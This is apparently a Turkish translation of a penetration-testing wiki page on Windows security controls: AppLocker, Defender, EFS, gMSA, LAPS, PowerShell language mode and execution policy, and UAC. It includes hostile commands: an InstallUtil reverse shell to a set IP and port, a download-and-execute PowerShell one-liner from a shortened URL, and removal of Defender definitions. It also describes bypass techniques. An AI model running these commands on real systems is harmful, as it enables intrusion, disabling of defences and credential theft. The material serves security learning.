# <span class="translation-source-anchor" id="windows-security-controls"></span>Windows Güvenlik Denetimleri

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker İlkesi

Uygulama izin listesi, bir sistemde bulunmasına ve çalıştırılmasına izin verilen onaylı yazılım uygulamalarının veya yürütülebilir dosyaların listesidir. Amaç, ortamı zararlı kötü amaçlı yazılımlardan ve kuruluşun belirli iş gereksinimlerine uymayan onaysız yazılımlardan korumaktır.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker), Microsoft'un **uygulama izin listesi çözümüdür** ve sistem yöneticilerine kullanıcıların **hangi uygulamaları ve dosyaları çalıştırabileceği** üzerinde denetim sağlar. Yürütülebilir dosyalar, betikler, Windows Installer dosyaları, DLL'ler, paketlenmiş uygulamalar ve paketlenmiş uygulama yükleyicileri üzerinde **ayrıntılı denetim** sağlar.\
Kuruluşların **cmd.exe ve PowerShell.exe'yi engellemesi** ve belirli dizinlere yazma erişimini kısıtlaması yaygındır; **ancak bunların tümü atlatılabilir**.

### <span class="translation-source-anchor" id="check"></span>Kontrol

Kara listeye/izin listesine alınmış dosya uzantılarını kontrol edin:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy`, aday dosyaları belirli bir kimlik için AppLocker ilkesine göre değerlendirir. Kuralları kullanıcıları veya grupları hedefleyebileceğinden, yükü çalıştıracak belirtece sahip hesabı test edin; `Get-AppLockerFileInformation` da kuralların eşleşebileceği yolu, karmayı ve yayıncı meta verilerini incelemek için kullanışlıdır.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Reddedilen bir test sonucunu uygulanmış bir engelleme olarak değerlendirmeden önce, **bu kural koleksiyonunun etkin uygulama modunu** ve Application Identity hizmetini inceleyin. `AuditOnly` kuralları değerlendirir ancak yürütmeye yine de izin verir; koleksiyonda kurallar varsa `NotConfigured`, devre dışı olmakla aynı anlama gelmez.<sup>[[7]](#references)</sup> Durdurulmuş bir `AppIDSvc`, AppLocker'ın ilkeyi uygulamasını engeller.<sup>[[9]](#references)</sup> Bu kontroller, gerçek bir atlatma ile dosyayı hiçbir zaman engellememiş bir ilkeyi birbirinden ayırmaya yardımcı olur. gerçek bir atlatmayı, dosyayı hiçbir zaman engellememiş bir ilkeden ayırır.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

Denetimli bir yürütme testi için AppLocker olay günlüğünü karşılaştırın: **8003/8006** , EXE/DLL'nin veya betik/MSI'nin denetim modunda engelleneceği anlamına gelir; **8004/8007** ise gerçekten engellendiğini gösterir. Hedeflenen yürütme yoluyla aynı dosya türünü ve kimliği kullanarak test edin.<sup>[[8]](#references)</sup>

Bu kayıt defteri yolu, AppLocker tarafından uygulanan yapılandırmaları ve ilkeleri içerir; böylece sistemde uygulanan geçerli kural kümesini inceleyebilirsiniz:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Atlatma

- AppLocker İlkesini atlatmak için kullanılabilecek **yazılabilir klasörler** : AppLocker, `C:\Windows\System32` veya `C:\Windows` içindeki dosyaların çalıştırılmasına izin veriyorsa, bunu **atlatmak** için kullanabileceğiniz **yazılabilir klasörler** vardır.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Yaygın olarak **güvenilen** [**"LOLBAS"**](https://lolbas-project.github.io/) ikilileri de AppLocker'ı atlatmak için kullanılabilir.
- **Kötü yazılmış kurallar da atlatılabilir**
  - Örneğin, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, herhangi bir yerde **`allowed` adlı bir klasör** oluşturabilirsiniz ve bu klasöre izin verilir.
  - Kuruluşlar ayrıca genellikle **`%System32%\WindowsPowerShell\v1.0\powershell.exe` yürütülebilir dosyasını engellemeye** odaklanır; ancak **diğer** [**PowerShell yürütülebilir dosyalarının konumlarını**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations) gibi `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` veya `PowerShell_ISE.exe` konumlarını gözden kaçırırlar.
- **DLL uygulaması,** sisteme getirebileceği ek yük ve hiçbir şeyin bozulmayacağından emin olmak için gereken test miktarı nedeniyle çok nadiren etkinleştirilir. Bu nedenle **DLL'leri arka kapı olarak kullanmak AppLocker'ı atlatmaya yardımcı olur**.
- Herhangi bir süreçte [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) veya [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) kullanarak **Powershell** kodu çalıştırabilir ve AppLocker'ı atlatabilirsiniz. Daha fazla bilgi için şuraya bakın: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Kimlik Bilgilerinin Depolanması

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Güvenlik Hesapları Yöneticisi (SAM)

Yerel kimlik bilgileri bu dosyada bulunur; parolalar karma değerleri olarak saklanır.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Yerel Güvenlik Yetkilisi (LSA) - LSASS

**Kimlik bilgileri** (karma değerleri) Tek Oturum Açma amacıyla bu alt sistemin **belleğinde** **saklanır** .\
**LSA** , yerel **güvenlik ilkesini** (parola ilkesi, kullanıcı izinleri...), **kimlik doğrulamayı**, **erişim belirteçlerini**... yönetir.\
Yerel oturum açma için sağlanan kimlik bilgilerini **SAM** dosyasında **denetleyen** ve etki alanı kullanıcısının kimliğini doğrulamak için **etki alanı denetleyicisiyle** **iletişim kuran** LSA'dır.

**Kimlik bilgileri** **LSASS sürecinin** içinde **saklanır** : Kerberos biletleri, NT ve LM karmaları, kolayca çözülebilen parolalar.

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA sırları

LSA bazı kimlik bilgilerini diske kaydedebilir:

- Active Directory bilgisayar hesabının parolası (etki alanı denetleyicisine erişilemiyorsa).
- Windows hizmeti hesaplarının parolaları
- Zamanlanmış görevlerin parolaları
- Daha fazlası (IIS uygulamalarının parolası...)

### NTDS.dit

Active Directory veritabanıdır. Yalnızca etki alanı denetleyicilerinde bulunur.

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender), Windows 10 ve Windows 11'de ve Windows Server sürümlerinde kullanılabilen bir antivirüstür. **`WinPEAS`** gibi yaygın sızma testi araçlarını **engeller** . Ancak bu **korumaları atlatmanın** yolları vardır.

### <span class="translation-source-anchor" id="check-1"></span>Kontrol

**Defender** 'ın **durumunu** denetlemek için **`Get-MpComputerStatus`** PS cmdlet'ini çalıştırabilirsiniz (**`RealTimeProtectionEnabled`** değerini kontrol ederek etkin olup olmadığını öğrenin):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Listelemek için şunu da çalıştırabilirsiniz:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Şifrelenmiş Dosya Sistemi (EFS)

EFS, **simetrik anahtar** olarak bilinen bir **Dosya Şifreleme Anahtarı (FEK)** kullanarak dosyaları şifreler. Bu anahtar, kullanıcının **açık anahtarıyla** şifrelenir ve dosyanın NTFS `$EFS` meta verilerinde (`$LOGGED_UTILITY_STREAM`) saklanır; sıradan bir `$DATA` alternatif veri akışında **saklanmaz** .<sup>[[10]](#references)</sup> Şifre çözme gerektiğinde, kullanıcının dijital sertifikasına ait karşılık gelen **özel anahtar** FEK'nin şifresini çözer. Yapılandırılmış bir veri kurtarma aracısının (DRA), Veri Kurtarma Alanı'nda FEK'nin ayrı bir şifrelenmiş kopyası bulunur.<sup>[[13]](#references)</sup>

**Kullanıcı tarafından başlatılmadan gerçekleşen şifre çözme senaryoları** şunlardır:

- Dosyalar veya klasörler [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table) gibi EFS kullanmayan bir dosya sistemine taşındığında şifreleri otomatik olarak çözülür.
- SMB/CIFS protokolü aracılığıyla ağ üzerinden gönderilen şifrelenmiş dosyaların şifresi, iletimden önce çözülür.

Bu şifreleme yöntemi, dosya sahibinin şifrelenmiş dosyalara **şeffaf erişimini** sağlar. Ancak yalnızca sahibin parolasını değiştirmek ve oturum açmak, dosyaların şifresini çözmeye yetmez.

**Önemli Noktalar**:

- EFS, kullanıcının açık anahtarıyla şifrelenen simetrik bir FEK kullanır.
- FEK'ye erişmek için şifre çözme işleminde kullanıcının özel anahtarı kullanılır.
- FAT32'ye kopyalama veya ağ üzerinden aktarma gibi belirli koşullarda şifre çözme otomatik olarak gerçekleşir.
- Sahip, şifrelenmiş dosyalara ek bir işlem yapmadan erişebilir.

### <span class="translation-source-anchor" id="check-efs-info"></span>EFS bilgilerini denetleme

EFS kullanıldığı sonucunu `%APPDATA%\Microsoft\Protect` yolundan çıkarmayın: bu konum, birçok Windows özelliğinin DPAPI ana anahtarlarını depolar.<sup>[[19]](#references)</sup> Bunun yerine, kullanıcı ve kurtarma sertifikalarını listelemek için şifrelenmiş bir dosyayı `cipher /c "C:\path\file"` komutuyla inceleyin. `cipher /e` ve `cipher /d` komutları, eşleşen özel anahtara sahip bir sorumlu için dosyaları şifreler ve şifrelerini çözer.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>EFS dosyalarının şifresini çözme

`cipher /c` bir kurtarma sertifikası listeliyorsa ve PFX dosyasında bu sertifikayla **eşleşen DRA özel anahtarınız** varsa, PFX dosyasını geçerli kullanıcının sertifika deposuna aktarın, ardından dosyanın şifresini çözün.<sup>[[11]](#references)[[12]](#references)</sup> Yeni oluşturulan bir DRA sertifikası eski dosyaların şifresini çözemez: dosya şifrelenirken sertifikanın açık anahtarı dosyaya zaten eklenmiş olmalıdır. NTFS ACL erişimi veya hesap parolasını sıfırlamak tek başına gerekli özel anahtarı sağlamaz.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Yetkili Sistem Olma

Bu yaklaşım, **kurban kullanıcının** ana bilgisayarda bir **süreç** **çalıştırıyor** olmasını gerektirir. Öyleyse, bir `meterpreter` oturumundan kullanıcının süreç belirtecini taklit edebilirsiniz (`incognito` içindeki `impersonate_token`). Alternatif olarak, kullanıcının işlemine `migrate`.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Kullanıcının Parolasını Bilme

Mimikatz, kullanıcının sertifikasını ve özel anahtarını içe aktarabilir, ardından bunları EFS ile korunan dosyaların şifresini çözmek için kullanabilir.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Grup Yönetilen Hizmet Hesapları (gMSA)

Microsoft, BT altyapılarındaki hizmet hesaplarının yönetimini kolaylaştırmak için **Grup Yönetilen Hizmet Hesaplarını (gMSA)** geliştirdi. Genellikle "**Parolanın süresi hiçbir zaman dolmaz**" ayarı etkin olan geleneksel hizmet hesaplarının aksine, gMSA'lar daha güvenli ve yönetilebilir bir çözüm sunar:

- **Otomatik Parola Yönetimi**: gMSA'lar, genellikle 30 günde bir değiştirilen karmaşık, 240 baytlık bir parola kullanır. Etki alanı denetleyicileri bu parolayı KDS anahtar materyalini kullanarak türetir; böylece parolaların elle güncellenmesi gerekmez.<sup>[[16]](#references)[[20]](#references)</sup>
- **Gelişmiş Güvenlik**: Bu hesaplar hesap kilitlenmelerinden etkilenmez ve etkileşimli oturum açma işlemleri için kullanılamaz; bu da güvenliklerini artırır.
- **Birden Fazla Ana Bilgisayar Desteği**: gMSA'lar birden fazla ana bilgisayar arasında paylaşılabilir; bu da onları birden çok sunucuda çalışan hizmetler için ideal kılar.
- **Zamanlanmış Görev Desteği**: Yönetilen hizmet hesaplarının aksine, gMSA'lar zamanlanmış görevleri çalıştırmayı destekler.
- **Basitleştirilmiş SPN Yönetimi**: Bilgisayarın sAMaccount ayrıntılarında veya DNS adında değişiklik olduğunda sistem, Hizmet Asıl Adı'nı (SPN) otomatik olarak günceller ve SPN yönetimini kolaylaştırır.

Etki alanı denetleyicisi, KDS'den türetilen parola materyalini kullanarak LDAP _**msDS-ManagedPassword**_ özniteliğini okuma sırasında oluşturur; bu değer bağımsız olarak depolanmış bir parola değildir. Normalde her 30 günde bir değişir.<sup>[[20]](#references)</sup> Döndürülen [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e), **şifrelenmiş bir parola değildir**: `CurrentPassword` alanı açık metin parolasını içerir.<sup>[[14]](#references)</sup> Erişim, `msDS-GroupMSAMembership` özniteliğine göre denetlenir; dolayısıyla alma izni verilen tüm sorumlular kapsam içindedir, yalnızca yöneticiler veya hizmet ana bilgisayarları değil.<sup>[[15]](#references)</sup> LDAP bağlantısı, örneğin LDAPS veya SASL mühürleme yoluyla gizlilik sağlamalıdır.<sup>[[20]](#references)</sup>

KDS kök anahtarının açığa çıkmasının ardından çevrimdışı parola türetme hakkında bilgi için [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md) sayfasına bakın.

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Bu parolayı [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:** ile okuyabilirsiniz.

```
/GMSAPasswordReader --AccountName jkohler
```

[**Daha fazla bilgi için bu gönderiye bakın**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Ayrıca, [bu web sayfasına](https://cube0x0.github.io/Relaying-for-gMSA/) göz atın; ... bir **NTLM geçiş saldırısı** gerçekleştirme ve **okuma** hakkında **parolasını** **gMSA'nın**.<sup>[[3]](#references)</sup>

## LAPS

Keşif sırasında **eski Microsoft LAPS** ile yerel **Windows LAPS** uygulamasını birbirinden ayırın. Windows LAPS, 11 Nisan 2023 tarihli Windows güncellemeleriyle sunuldu ve yönetilen bir yerel yönetici parolasını **Windows Server Active Directory** 'ye veya **Microsoft Entra ID**'ye yedekleyebilir. AD destekli dağıtımlarda parolaları ayrıca şifreleyebilir, şifrelenmiş parola geçmişini saklayabilir ve bir etki alanı denetleyicisinin DSRM parolasını yönetebilir. İndirilebilir eski MSI, yeni Windows sürümlerinde kullanımdan kaldırılmıştır; ancak Windows LAPS eski öykünme modunda çalışabilir.<sup>[[6]](#references)</sup>

Eski Microsoft LAPS ve Windows LAPS ayrı uygulamalar olduğundan, öznitelik veya cmdlet'e özgü saldırıları uygulamadan önce hangisinin dağıtıldığını belirleyin. Bağlantılı sayfada, bu prosedürleri burada yinelemeden keşif, ACL numaralandırması, alma, süre sonu değiştirme ve çevrimdışı kurtarma ele alınıyor.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PS Kısıtlı Dil Modu

PowerShell [**Kısıtlı Dil Modu**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/), PowerShell’i etkili bir şekilde kullanmak için gereken özelliklerin çoğunu **kısıtlar** ; örneğin COM nesnelerini engeller, yalnızca onaylanmış .NET türlerine izin verir ve XAML tabanlı iş akışlarını, PowerShell sınıflarını ve daha fazlasını devre dışı bırakır.

### <span class="translation-source-anchor" id="check-2"></span>**Kontrol et**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Atlatma

`powershell.exe -Version 2`, yalnızca isteğe bağlı PowerShell 2 altyapısının yüklü olduğu ana makinelerde kullanılan eski bir sürüm düşürme yöntemiydi. Güncellenmiş Windows 11 24H2 veya Windows Server 2025 sürümlerine artık dahil değildir; bunu güncel bir CLM atlatma yöntemi olarak değerlendirmeyin.<sup>[[17]](#references)</sup> Uygulama denetimi altında PowerShell, güvenilmeyen kodu Kısıtlı Dil'de çalıştırır, ilke tarafından güvenilen betikler ise Tam Dil'de çalışabilir.<sup>[[18]](#references)</sup>

Daha eski yapılandırmalar için [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM) kullanabilirsiniz.\
**Derlemek için şunları yapmanız gerekebilir:** **** _**Başvuru Ekle**_ -> _Gözat_ ->_Gözat_ -> ekleyin `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` ve **projeyi .Net4.5’e geçirin**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Doğrudan atlatma:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Ters kabuk:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Kısıtlı modu atlayarak herhangi bir işlemdeki Powershell kodunu **yürütmek** için [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) veya [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) kullanabilirsiniz. Daha fazla bilgi için şuraya bakın: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PS Yürütme İlkesi

Varsayılan olarak **kısıtlı.** olarak ayarlanmıştır. Bu ilkeyi atlatmanın başlıca yolları:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Daha fazlasını [burada](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/) bulabilirsiniz<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Güvenlik Destek Sağlayıcısı Arayüzü (SSPI)

Kullanıcıların kimliğini doğrulamak için kullanılabilen API’dir.

İletişim kurmak isteyen iki makine için uygun protokolü bulma görevi SSPI'ye düşer. Bunun için tercih edilen yöntem Kerberos'tur. Ardından SSPI, hangi kimlik doğrulama protokolünün kullanılacağını belirler; bu kimlik doğrulama protokollerine Güvenlik Desteği Sağlayıcısı (SSP) denir, her Windows makinesinde DLL biçiminde bulunurlar ve iletişim kurabilmeleri için her iki makinenin de aynı protokolü desteklemesi gerekir.

### <span class="translation-source-anchor" id="main-ssps"></span>Başlıca SSP'ler

- **Kerberos**: Tercih edilen seçenek
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** ve **NTLMv2**: Uyumluluk amacıyla
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Web sunucuları ve LDAP; parola MD5 karması biçiminde
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL ve TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Kullanılacak protokolü (Kerberos veya NTLM; varsayılan Kerberos'tur) belirlemek için kullanılır.
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Anlaşma süreci birkaç yöntem ya da yalnızca bir yöntem sunabilir.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Kullanıcı Hesabı Denetimi

[Kullanıcı Hesabı Denetimi (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works), **yükseltilmiş ayrıcalık gerektiren işlemler için onay istemi** sunan bir özelliktir.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [AppLocker ve PowerShell kısıtlı dil modunu atlatma](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [nasıl yapılır ~ EFS dosyalarının şifresini çözme](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [gMSA için aktarma](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [PowerShell yürütme ilkesini atlatmanın 15 yolu](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [AppLocker Windows PowerShell cmdlet'lerini kullanma](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Windows LAPS genel bakış](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [AppLocker kurallarıyla çalışma](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [AppLocker ile Olay Görüntüleyicisi'ni kullanma](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [AppLocker işlemleri ve etkileşimleri](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Dosya akışları (yerel dosya sistemleri)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Cipher komutu](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Certutil komutu](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Kurtarma aracısının EFS özel anahtarını yedekleme](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [ms-DS-GroupMSAMembership özniteliği](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Güvenli grup yönetilen hizmet hesapları](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Windows istemcisinden kaldırılan özellikler](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [PowerShell'i güvenli hale getirmek için App Control'ü kullanma](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [4693 olayı ve DPAPI ana anahtarları](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [msDS-ManagedPassword oluşturma](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
